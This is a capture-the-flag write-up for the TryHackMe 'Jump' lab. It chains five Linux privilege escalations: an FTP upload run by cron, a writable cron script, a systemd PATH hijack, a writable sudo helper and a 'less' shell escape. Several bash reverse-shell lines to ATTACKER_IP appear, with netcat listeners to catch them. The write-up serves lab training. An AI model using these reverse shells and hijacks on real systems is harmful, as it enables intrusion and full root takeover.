# TryHackMe: Jump — Writeup

**Room:** [Jump](https://tryhackme.com/room/jump)  
**Platform:** TryHackMe  
**Difficulty:** Medium  
**OS:** Linux (Ubuntu)  
**Category:** Privilege Escalation Chain  

---

## Overview

Jump is a Linux privilege escalation lab simulating a CI/CD pipeline environment with five distinct user accounts. The kill-chain requires lateral movement through each account via different misconfiguration classes: anonymous FTP upload triggering cron execution, group-writable scripts, systemd PATH hijacking, sudo misconfigurations with writable helper scripts, and GTFObins shell escapes.

**Kill-chain:** `anonymous` → `recon_user` → `dev_user` → `monitor_user` → `ops_user` → `root`

---

## Recon

### Nmap Scan

```bash
nmap -sCV -p- <TARGET_IP>
```

| Port | Service | Version |
|------|---------|---------|
| 21   | FTP     | vsftpd 3.0.5 (anonymous login allowed) |
| 22   | SSH     | OpenSSH |

FTP anonymous access reveals a `/incoming` subdirectory with write permissions.

---

## Step 1: anonymous → recon_user — FTP Upload + Cron Execution

**Vector:** CWE-276 (Incorrect Default Permissions), ATT&CK T1053.003 (Cron)

A cron job (`scan_uploads.sh`) monitors `/srv/ftp/incoming/` and executes any `.sh` files it finds as `recon_user`.

The first payload is critical — it must preserve the `healthcheck.service` that we will exploit later (see [Lessons Learned](#lessons-learned) for why).

**stage1.sh:**

```bash
#!/bin/bash
# Step 1: Write a clean ps wrapper to preserve healthcheck.service
echo '#!/bin/bash
/usr/bin/ps "$@"' > /opt/dev/bin/ps
chmod +x /opt/dev/bin/ps

# Step 2: Reverse shell
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

**Upload via FTP:**

```bash
ftp <TARGET_IP>
# login: anonymous / (blank)
cd incoming
put /tmp/stage1.sh
```

> **Note:** You must `cd incoming` before uploading — anonymous can only write to this subdirectory. Otherwise you get `553 Could not create file`.

**Catch the shell:**

```bash
nc -lvnp 4444
```

Result: shell as `recon_user`.

---

## Step 2: recon_user → dev_user — Group-Writable Cron Script

**Vector:** CWE-276 (Incorrect Default Permissions), ATT&CK T1053.003 (Cron)

The file `/opt/dev/backup.sh` is group-writable and executed by cron every minute as `dev_user`. Overwrite it with a reverse shell:

```bash
echo 'bash -i >& /dev/tcp/ATTACKER_IP/5555 0>&1' > /opt/dev/backup.sh
```

```bash
nc -lvnp 5555
```

Result: shell as `dev_user`.

**Flag (dev_user):** `THM{REDACTED-****-****-****-REDACTED}`

---

## Step 3: dev_user → monitor_user — systemd PATH Hijack

**Vector:** CWE-426 (Untrusted Search Path), ATT&CK T1574.007 (PATH Interception)

The `healthcheck.service` runs as `monitor_user` and sets a custom PATH:

```ini
[Service]
Type=simple
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```

The `healthcheck` binary calls `ps`, which resolves through PATH — `/opt/dev/bin/` is searched first and is writable by `dev_user`.

The `healthcheck.timer` fires this service every 60 seconds via `OnUnitActiveSec=60`.

**Replace the ps wrapper with a payload:**

```bash
cat > /opt/dev/bin/ps << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/6666 0>&1 &
/usr/bin/ps "$@"
EOF
chmod +x /opt/dev/bin/ps
```

> **CRITICAL:** The reverse shell **must** be backgrounded with `&`, and the real `/usr/bin/ps` must execute and return. If the shell runs in the foreground, `healthcheck.service` hangs indefinitely, `OnUnitActiveSec` never schedules the next run, and the timer dies permanently — `Trigger: n/a`, `active (elapsed)`. This was the multi-session blocker.

```bash
nc -lvnp 6666
```

Result: shell as `monitor_user`.

**Flag (monitor_user):** `THM{c1e9a***-2d44-****-9f7e-3b6c2d*****}`

---

## Step 4: monitor_user → ops_user — sudo + Writable Helper Script

**Vector:** CWE-269 (Improper Privilege Management), ATT&CK T1548.003 (Sudo)

```bash
sudo -l
# (ops_user) NOPASSWD: /usr/local/bin/deploy.sh
```

Inspecting `/usr/local/bin/deploy.sh`:

```bash
#!/bin/bash
cd /opt/app 2>/dev/null
./deploy_helper.sh
```

It calls `./deploy_helper.sh` via a relative path. The file `/opt/app/deploy_helper.sh` is **owned by monitor_user** — we can overwrite it:

```bash
echo 'bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1' > /opt/app/deploy_helper.sh
sudo -u ops_user /usr/local/bin/deploy.sh
```

```bash
nc -lvnp 7777
```

Result: shell as `ops_user`.

**Flag (ops_user):** `THM{REDACTED-****-****-****-REDACTED}`

---

## Step 5: ops_user → root — GTFObins `less` Shell Escape

**Vector:** CWE-269 (Improper Privilege Management), ATT&CK T1548.003 (Sudo)

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/less
# env_keep+=LESS
```

The `less` pager supports shell escape via `!command` in interactive mode (GTFObins).

**Gotcha:** A non-interactive shell causes `less` to dump file contents to stdout instead of opening the pager. Upgrade the shell first:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then:

```bash
sudo /usr/bin/less /etc/passwd
```

Inside `less`, type:

```
!/bin/bash
```

Result: root shell.

**Flag (root):** `THM{2b8e6c**-1d55-****-a3c7-5e9d1b******}`

---

## Kill-Chain Summary

| # | From → To | Technique | ATT&CK | CWE |
|---|-----------|-----------|--------|-----|
| 1 | anon → recon_user | FTP anon upload + cron exec | T1053.003 | CWE-276 |
| 2 | recon_user → dev_user | Group-writable cron script | T1053.003 | CWE-276 |
| 3 | dev_user → monitor_user | systemd PATH hijack (`/opt/dev/bin/ps`) | T1574.007 | CWE-426 |
| 4 | monitor_user → ops_user | sudo deploy.sh + writable `deploy_helper.sh` | T1548.003 | CWE-269 |
| 5 | ops_user → root | GTFObins `less` shell escape (`!/bin/bash`) | T1548.003 | CWE-269 |

---

## Lessons Learned

### 1. systemd OnUnitActiveSec ≠ Cron

This was the **critical lesson** of the room and a multi-session blocker (started June 2026, solved December 2026).

**Cron** fires on a fixed schedule regardless of whether the previous execution completed. **systemd monotonic timers** (`OnUnitActiveSec`) only schedule the next run *after the current service exits cleanly*. If the service hangs (e.g., a foreground reverse shell replacing a called binary), the timer enters `active (elapsed)` state with `Trigger: n/a` and **never fires again** without a root-level restart.

**Pattern for systemd PATH hijack exploitation:**
1. Deploy a **clean wrapper first** (via initial FTP payload) to preserve the service alive throughout the entire chain.
2. When hijacking: **always background the shell** (`&`) and **pass through to the real binary** so the service completes normally.

### 2. FTP Anonymous Upload Directory

`553 Could not create file` means you're in the wrong directory, not that permissions are denied globally. Anonymous FTP typically restricts writes to a specific subdirectory (`incoming/`).

### 3. GTFObins `less` Requires PTY

The `less` shell escape (`!/bin/bash`) only works in interactive (pager) mode. Without a PTY, `less` falls back to dumping the file to stdout. Always upgrade shells with `python3 -c 'import pty; pty.spawn("/bin/bash")'` before attempting pager-based escapes.

### 4. Relative Path in sudo Scripts

When a privileged script uses relative paths (`./deploy_helper.sh`), the actual file resolved depends on the `cd` target within the script. If the resolved file is writable by the calling user, it's a trivial escalation vector — overwrite the helper, trigger the sudo script.

---

## Tools Used

- nmap, ftp (CLI), netcat (nc), python3 (PTY upgrade)
- No specialized tools required — pure Linux native exploitation

---

## References

- [GTFObins — less](https://gtfobins.github.io/gtfobins/less/)
- [systemd.timer — OnUnitActiveSec](https://www.freedesktop.org/software/systemd/man/systemd.timer.html)
- CWE-276: Incorrect Default Permissions
- CWE-426: Untrusted Search Path
- CWE-269: Improper Privilege Management
- ATT&CK T1053.003, T1574.007, T1548.003
